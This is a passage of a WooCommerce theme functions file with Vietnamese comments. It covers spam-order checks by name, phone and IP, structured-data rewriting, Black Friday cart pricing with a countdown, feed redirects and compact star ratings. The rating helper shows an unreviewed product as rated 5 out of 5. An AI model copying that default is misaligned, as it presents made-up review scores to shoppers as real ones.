add_action('woocommerce_checkout_order_processed', 'check_spam_order', 10, 1);

// Hook vào quá trình tạo đơn hàng từ admin
add_action('woocommerce_new_order', 'check_spam_order', 10, 1);

// Thêm validation trong quá trình checkout
add_action('woocommerce_checkout_process', 'validate_checkout_spam');
function validate_checkout_spam() {
    $billing_first_name = sanitize_text_field($_POST['billing_first_name'] ?? '');
    $billing_last_name = sanitize_text_field($_POST['billing_last_name'] ?? '');
    $billing_phone = sanitize_text_field($_POST['billing_phone'] ?? '');
    $client_ip = get_client_ip();
    
    $full_name = strtolower($billing_first_name . ' ' . $billing_last_name);
    
    // Kiểm tra tên "Oila"
    if (strpos($full_name, 'oila') !== false) {
        wc_add_notice('Tên khách hàng không hợp lệ.', 'error');
        return;
    }
    
    // Kiểm tra số điện thoại
    // if (!empty($billing_phone) && !check_vietnamese_phone_number($billing_phone)) {
    //     wc_add_notice('Số điện thoại không đúng định dạng Việt Nam.', 'error');
    //     return;
    // }
    
    // Kiểm tra IP (chỉ cảnh báo, không chặn hoàn toàn)
    // if (!empty($client_ip) && !is_vietnamese_ip($client_ip)) {
    //     // Log warning
    //     error_log('WARNING: Non-Vietnamese IP detected during checkout: ' . $client_ip);
    // }
}

// Thêm cột spam status vào admin orders
add_filter('manage_edit-shop_order_columns', 'add_spam_status_column');
function add_spam_status_column($columns) {
    $new_columns = array();
    foreach ($columns as $key => $column) {
        $new_columns[$key] = $column;
        if ($key === 'order_status') {
            $new_columns['spam_status'] = 'Spam Check';
        }
    }
    return $new_columns;
}

add_action('manage_shop_order_posts_custom_column', 'add_spam_status_column_content', 10, 2);
function add_spam_status_column_content($column, $post_id) {
    if ($column === 'spam_status') {
        $order = wc_get_order($post_id);
        if ($order) {
            $billing_first_name = $order->get_billing_first_name();
            $billing_last_name = $order->get_billing_last_name();
            $billing_phone = $order->get_billing_phone();
            $client_ip = get_client_ip();
            
            $full_name = strtolower($billing_first_name . ' ' . $billing_last_name);
            $is_spam = false;
            $spam_reasons = array();
            
            if (strpos($full_name, 'oila') !== false) {
                $is_spam = true;
                $spam_reasons[] = 'Tên Oila';
            }
            
            if (!empty($billing_phone) && !check_vietnamese_phone_number($billing_phone)) {
                $is_spam = true;
                $spam_reasons[] = 'SĐT không VN';
            }
            
            if (!empty($client_ip) && !is_vietnamese_ip($client_ip)) {
                $is_spam = true;
                $spam_reasons[] = 'IP không VN';
            }
            
            if ($is_spam) {
                echo '<span style="background: #ff6b6b; color: white; padding: 2px 6px; border-radius: 3px; font-size: 11px;">SPAM</span>';
                echo '<br><small style="color: #666;">' . implode(', ', $spam_reasons) . '</small>';
            } else {
                echo '<span style="background: #51cf66; color: white; padding: 2px 6px; border-radius: 3px; font-size: 11px;">OK</span>';
            }
        }
    }
}

// Thêm filter để lọc đơn hàng spam trong admin
add_action('restrict_manage_posts', 'add_spam_filter_dropdown');
function add_spam_filter_dropdown() {
    global $typenow;
    if ($typenow === 'shop_order') {
        $selected = isset($_GET['spam_filter']) ? $_GET['spam_filter'] : '';
        ?>
        <select name="spam_filter">
            <option value="">Tất cả đơn hàng</option>
            <option value="spam" <?php selected($selected, 'spam'); ?>>Đơn hàng spam</option>
            <option value="clean" <?php selected($selected, 'clean'); ?>>Đơn hàng sạch</option>
        </select>
        <?php
    }
}

add_filter('parse_query', 'filter_orders_by_spam_status');
function filter_orders_by_spam_status($query) {
    global $pagenow, $typenow;
    
    if ($pagenow === 'edit.php' && $typenow === 'shop_order' && isset($_GET['spam_filter']) && !empty($_GET['spam_filter'])) {
        $spam_filter = $_GET['spam_filter'];
        
        if ($spam_filter === 'spam') {
            $query->set('meta_query', array(
                array(
                    'key' => '_billing_first_name',
                    'value' => 'oila',
                    'compare' => 'LIKE'
                )
            ));
        } elseif ($spam_filter === 'clean') {
            $query->set('meta_query', array(
                array(
                    'key' => '_billing_first_name',
                    'value' => 'oila',
                    'compare' => 'NOT LIKE'
                )
            ));
        }
    }
}

add_action( 'template_redirect', function() {
	if ( is_admin() ) { return; }
	ob_start( function( $html ) {
		if ( stripos( $html, 'application/ld+json' ) === false ) { return $html; }
		return preg_replace_callback(
			'#<script[^>]*type=["\']application/ld\+json["\'][^>]*>(.*?)</script>#is',
			function( $m ) {
				$json = trim( $m[1] );
				$data = json_decode( $json, true );
				if ( json_last_error() !== JSON_ERROR_NONE || $data === null ) { return $m[0]; }
				if ( ! function_exists( '_tgb_strip_variants_recursive' ) ) {
					function _tgb_strip_variants_recursive( &$node ) {
						if ( is_array( $node ) ) {
							if ( isset( $node['@type'] ) ) {
								$types = (array) $node['@type'];
								if ( in_array( 'ProductGroup', $types, true ) ) {
									$types = array_values( array_diff( $types, array( 'ProductGroup' ) ) );
									$types[] = 'Product';
									$node['@type'] = count( $types ) === 1 ? $types[0] : array_values( array_unique( $types ) );
								}
								foreach ( array( 'hasVariant', 'hasVariants', 'isVariantOf' ) as $k ) {
									if ( isset( $node[ $k ] ) ) { unset( $node[ $k ] ); }
								}
							}
							foreach ( $node as &$child ) { _tgb_strip_variants_recursive( $child ); }
						}
					}
				}
				_tgb_strip_variants_recursive( $data );
				$new = json_encode( $data, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE );
				if ( ! $new ) { return $m[0]; }
				return str_replace( $m[1], $new, $m[0] );
			},
			$html
		);
	} );
}, 1 );

// Hàm lấy thông tin scheduled sale (hỗ trợ cả sản phẩm biến thể)
function get_scheduled_sale_info($product_id) {
    // Kiểm tra xem có bật tính năng lễ hội không
    $le_hoi_enabled = get_field('le_hoi_enabled', 'option');
    if (!$le_hoi_enabled) {
        return false;
    }
    
    // Lấy danh sách categories được chọn trong ACF options
    $selected_categories = get_field('le_hoi_categories', 'option');
    if (empty($selected_categories)) {
        return false;
    }
    
    // Kiểm tra sản phẩm có thuộc các categories được chọn không
    $product_categories = wp_get_post_terms($product_id, 'product_cat', array('fields' => 'ids'));
    $is_in_selected_category = false;
    
    foreach ($product_categories as $cat_id) {
        if (in_array($cat_id, $selected_categories)) {
            $is_in_selected_category = true;
            break;
        }
    }
    
    if (!$is_in_selected_category) {
        return false;
    }
    
    // Lấy product object
    $product = wc_get_product($product_id);
    if (!$product) {
        return false;
    }
    
    // Lấy tên lễ hội từ ACF options
    $sale_name = get_field('le_hoi_name', 'option');
    
    $sale_price = null;
    $sale_start = null;
    $sale_end = null;
    
    // Kiểm tra loại sản phẩm
    if ($product->is_type('variable')) {
        // Sản phẩm biến thể - lấy thông tin từ variation đầu tiên có sale
        $variations = $product->get_available_variations();
        
        if (!empty($variations)) {
            // Tìm variation đầu tiên có sale price và schedule
            foreach ($variations as $variation_data) {
                $variation = wc_get_product($variation_data['variation_id']);
                
                if ($variation && $variation->is_on_sale()) {
                    $variation_sale_price = $variation->get_sale_price();
                    $variation_sale_start = $variation->get_date_on_sale_from();
                    $variation_sale_end = $variation->get_date_on_sale_to();
                    
                    if ($variation_sale_price && $variation_sale_start && $variation_sale_end) {
                        $sale_price = $variation_sale_price;
                        $sale_start = $variation_sale_start;
                        $sale_end = $variation_sale_end;
                        break; // Dùng variation đầu tiên tìm được
                    }
                }
            }
            
            // Nếu không tìm thấy variation nào có schedule, lấy variation rẻ nhất
            if (!$sale_price && !empty($variations)) {
                $min_price = null;
                $selected_variation = null;
                
                foreach ($variations as $variation_data) {
                    $variation = wc_get_product($variation_data['variation_id']);
                    
                    if ($variation) {
                        $var_sale_start = $variation->get_date_on_sale_from();
                        $var_sale_end = $variation->get_date_on_sale_to();
                        $var_sale_price = $variation->get_sale_price();
                        
                        if ($var_sale_start && $var_sale_end && $var_sale_price) {
                            if ($min_price === null || floatval($var_sale_price) < $min_price) {
                                $min_price = floatval($var_sale_price);
                                $selected_variation = $variation;
                            }
                        }
                    }
                }
                
                if ($selected_variation) {
                    $sale_price = $selected_variation->get_sale_price();
                    $sale_start = $selected_variation->get_date_on_sale_from();
                    $sale_end = $selected_variation->get_date_on_sale_to();
                }
            }
        }
    } else {
        // Sản phẩm đơn giản - lấy trực tiếp
        $sale_price = $product->get_sale_price();
        $sale_start = $product->get_date_on_sale_from();
        $sale_end = $product->get_date_on_sale_to();
    }
    
    // Kiểm tra có đầy đủ thông tin không
    if (empty($sale_price) || !$sale_start || !$sale_end) {
        return false;
    }
    
    // Convert to timestamp
    $start_timestamp = $sale_start->getTimestamp();
    $end_timestamp = $sale_end->getTimestamp();
    $current_timestamp = current_time('timestamp');
    
    // Xác định trạng thái
    $status = 'inactive';
    if ($current_timestamp < $start_timestamp) {
        $status = 'upcoming'; // Sắp diễn ra
    } elseif ($current_timestamp >= $start_timestamp && $current_timestamp <= $end_timestamp) {
        $status = 'active'; // Đang diễn ra
    }
    
    return array(
        'name' => $sale_name ?: 'Khuyến mãi',
        'price' => $sale_price,
        'start_timestamp' => $start_timestamp,
        'end_timestamp' => $end_timestamp,
        'status' => $status
    );
}

// ===== HIỂN THỊ GIÁ BLACK FRIDAY TRONG GIỎ HÀNG =====

// 1. Thêm badge "BLACK FRIDAY" vào tên sản phẩm trong giỏ hàng
add_filter('woocommerce_cart_item_name', 'add_blackfriday_badge_to_cart_item', 10, 3);
function add_blackfriday_badge_to_cart_item($product_name, $cart_item, $cart_item_key) {
    $product_id = $cart_item['product_id'];
    $variation_id = $cart_item['variation_id'];
    
    // Lấy thông tin sale từ function có sẵn
    $sale_info = get_scheduled_sale_info($product_id);
    
    if (!$sale_info || $sale_info['status'] !== 'active') {
        return $product_name;
    }
    
    // Thêm badge Black Friday
    $badge = '<span class="cart-blackfriday-badge" style="
        background: linear-gradient(135deg, #ff6b6b 0%, #ee5a6f 100%);
        color: white;
        padding: 3px 10px;
        border-radius: 4px;
        font-size: 11px;
        font-weight: bold;
        margin-left: 10px;
        display: inline-block;
        vertical-align: middle;
    ">🔥 BLACK FRIDAY</span>';
    
    return $product_name . $badge;
}

//chặn toàn bộ feed thừa thãi không cần thiết ảnh hưởng đến ngân sách crawl
function disable_all_feeds() {
    wp_redirect(home_url(), 301);
    exit;
}
add_action('do_feed', 'disable_all_feeds', 1);
add_action('do_feed_rdf', 'disable_all_feeds', 1);
add_action('do_feed_rss', 'disable_all_feeds', 1);
add_action('do_feed_rss2', 'disable_all_feeds', 1);
add_action('do_feed_atom', 'disable_all_feeds', 1);
add_action('do_feed_rss2_comments', 'disable_all_feeds', 1);
add_action('do_feed_atom_comments', 'disable_all_feeds', 1);
remove_action('wp_head', 'feed_links', 2);
remove_action('wp_head', 'feed_links_extra', 3);

// 2. Hiển thị giá gạch ngang và giá khuyến mãi
add_filter('woocommerce_cart_item_price', 'show_blackfriday_price_in_cart', 10, 3);
function show_blackfriday_price_in_cart($price, $cart_item, $cart_item_key) {
    $product_id = $cart_item['product_id'];
    $variation_id = $cart_item['variation_id'];
    
    // Lấy product
    $actual_product_id = $variation_id ? $variation_id : $product_id;
    $product = wc_get_product($actual_product_id);
    
    if (!$product) {
        return $price;
    }
    
    // Kiểm tra có sale info không
    $sale_info = get_scheduled_sale_info($product_id);
    
    if (!$sale_info || $sale_info['status'] !== 'active') {
        return $price;
    }
    
    // Lấy giá gốc và giá sale
    $regular_price = $product->get_regular_price();
    $sale_price = $product->get_sale_price();
    
    if (!$sale_price) {
        return $price;
    }
    
    // Tính % giảm giá
    $discount_percent = 0;
    if ($regular_price > 0) {
        $discount_percent = round((($regular_price - $sale_price) / $regular_price) * 100);
    }
    
    // Format giá
    $regular_price_html = '<del style="color: #999; font-size: 14px;">' . wc_price($regular_price) . '</del>';
    $sale_price_html = '<span style="color: #ee5a6f; font-weight: bold; font-size: 16px;">' . wc_price($sale_price) . '</span>';
    $discount_badge = '<span style="
        background: #ee5a6f;
        color: white;
        padding: 2px 6px;
        border-radius: 3px;
        font-size: 11px;
        margin-left: 5px;
        font-weight: bold;
    ">-' . $discount_percent . '%</span>';
    
    return '<div class="cart-price-wrapper">' . 
           $regular_price_html . '<br>' . 
           $sale_price_html . ' ' . $discount_badge . 
           '</div>';
}

// 3. Hiển thị tổng tiền có giá gạch ngang
add_filter('woocommerce_cart_item_subtotal', 'show_blackfriday_subtotal_in_cart', 10, 3);
function show_blackfriday_subtotal_in_cart($subtotal, $cart_item, $cart_item_key) {
    $product_id = $cart_item['product_id'];
    $variation_id = $cart_item['variation_id'];
    $quantity = $cart_item['quantity'];
    
    // Lấy product
    $actual_product_id = $variation_id ? $variation_id : $product_id;
    $product = wc_get_product($actual_product_id);
    
    if (!$product) {
        return $subtotal;
    }
    
    // Kiểm tra có sale info không
    $sale_info = get_scheduled_sale_info($product_id);
    
    if (!$sale_info || $sale_info['status'] !== 'active') {
        return $subtotal;
    }
    
    // Lấy giá
    $regular_price = $product->get_regular_price();
    $sale_price = $product->get_sale_price();
    
    if (!$sale_price) {
        return $subtotal;
    }
    
    // Tính tổng
    $regular_total = $regular_price * $quantity;
    $sale_total = $sale_price * $quantity;
    
    $regular_total_html = '<del style="color: #999; font-size: 14px;">' . wc_price($regular_total) . '</del>';
    $sale_total_html = '<span style="color: #ee5a6f; font-weight: bold; font-size: 16px;">' . wc_price($sale_total) . '</span>';
    
    return '<div class="cart-subtotal-wrapper">' . 
           $regular_total_html . '<br>' . 
           $sale_total_html . 
           '</div>';
}

// 4. Thêm thông báo countdown vào phần tổng cộng
add_action('woocommerce_cart_totals_before_order_total', 'add_blackfriday_notice_to_cart');
function add_blackfriday_notice_to_cart() {
    // Kiểm tra xem có sản phẩm Black Friday trong cart không
    $has_blackfriday = false;
    $end_timestamp = 0;
    
    foreach (WC()->cart->get_cart() as $cart_item) {
        $product_id = $cart_item['product_id'];
        $sale_info = get_scheduled_sale_info($product_id);
        
        if ($sale_info && $sale_info['status'] === 'active') {
            $has_blackfriday = true;
            $end_timestamp = $sale_info['end_timestamp'];
            break;
        }
    }
    
    if (!$has_blackfriday) {
        return;
    }
    
    // Tính thời gian còn lại
    $now = current_time('timestamp');
    $time_left = $end_timestamp - $now;
    
    if ($time_left > 0) {
        $days = floor($time_left / 86400);
        $hours = floor(($time_left % 86400) / 3600);
        $minutes = floor(($time_left % 3600) / 60);
        
        echo '<tr class="blackfriday-notice">
            <td colspan="2" style="
                background: linear-gradient(135deg, #fff5e6 0%, #ffe8cc 100%);
                padding: 15px;
                border-radius: 8px;
                border: 2px dashed #ff9800;
            ">
                <div style="text-align: center;">
                    <strong style="color: #ee5a6f; font-size: 16px;">🔥 BLACK FRIDAY - ƯU ĐÃI CÓ HẠN!</strong><br>
                    <span style="color: #666; font-size: 14px; margin-top: 5px; display: inline-block;">
                        ⏰ Chỉ còn: <strong style="color: #ee5a6f;">' . $days . ' ngày ' . $hours . ' giờ ' . $minutes . ' phút</strong>
                    </span>
                </div>
            </td>
        </tr>';
    }
}

// 5. CSS bổ sung cho responsive
add_action('wp_head', 'blackfriday_cart_custom_css');
function blackfriday_cart_custom_css() {
    if (!is_cart()) {
        return;
    }
    ?>
    <style>
        /* Cart table styling */
        .woocommerce-cart-form .cart-blackfriday-badge {
            white-space: nowrap;
        }
        
        .cart-price-wrapper,
        .cart-subtotal-wrapper {
            line-height: 1.4;
        }
        
        .cart-price-wrapper del,
        .cart-subtotal-wrapper del {
            display: block;
            margin-bottom: 3px;
        }
        
        /* Responsive */
        @media (max-width: 768px) {
            .cart-blackfriday-badge {
                display: block !important;
                margin-left: 0 !important;
                margin-top: 5px;
                width: fit-content;
            }
            
            .cart-price-wrapper,
            .cart-subtotal-wrapper {
                font-size: 14px;
            }
            
            .blackfriday-notice td {
                padding: 10px !important;
            }
            
            .blackfriday-notice strong {
                font-size: 14px !important;
            }
        }
    </style>
    <?php
}

// 6. QUAN TRỌNG: Đảm bảo giá được áp dụng đúng trong cart
add_action('woocommerce_before_calculate_totals', 'apply_blackfriday_price_to_cart', 99, 1);
function apply_blackfriday_price_to_cart($cart) {
    if (is_admin() && !defined('DOING_AJAX')) return;
    if (did_action('woocommerce_before_calculate_totals') >= 2) return;
    
    foreach ($cart->get_cart() as $cart_item) {
        $product_id = $cart_item['product_id'];
        $variation_id = $cart_item['variation_id'];
        
        // Kiểm tra sale info
        $sale_info = get_scheduled_sale_info($product_id);
        
        if (!$sale_info || $sale_info['status'] !== 'active') {
            continue;
        }
        
        // Lấy product và set giá sale
        $actual_product_id = $variation_id ? $variation_id : $product_id;
        $_product = wc_get_product($actual_product_id);
        
        if ($_product && $_product->get_sale_price()) {
            $cart_item['data']->set_price($_product->get_sale_price());
        }
    }
}

/**
 * Điểm đánh giá dạng ngắn: ví dụ "4.5" + <i class="fa fa-star star-color"> (thay block star-rating dài của WooCommerce).
 */
function netsa_compact_rating_html( $average, $rating_count = 0 ) {
    $count = (int) $rating_count;
    $avg   = $count > 0 ? max( 0, min( 5, (float) $average ) ) : 5;

    $whole   = ( abs( $avg - round( $avg ) ) < 0.001 );
    $display = $whole ? (string) (int) round( $avg ) : number_format( $avg, 1, '.', '' );

    if ( $count > 0 ) {
        /* translators: 1: rating value, 2: number of reviews */
        $aria = sprintf( __( 'Được xếp hạng %1$s trên 5, %2$d đánh giá', NETSA_TEXTDOMAIN ), $display, $count );
    } else {
        /* translators: %s: rating value */
        $aria = sprintf( __( 'Xếp hạng %s trên 5', NETSA_TEXTDOMAIN ), $display );
    }

    return '<span class="rating-compact" role="img" aria-label="' . esc_attr( $aria ) . '">'
        . esc_html( $display )
        . ' <i class="fa fa-star star-color" aria-hidden="true"></i></span>';
}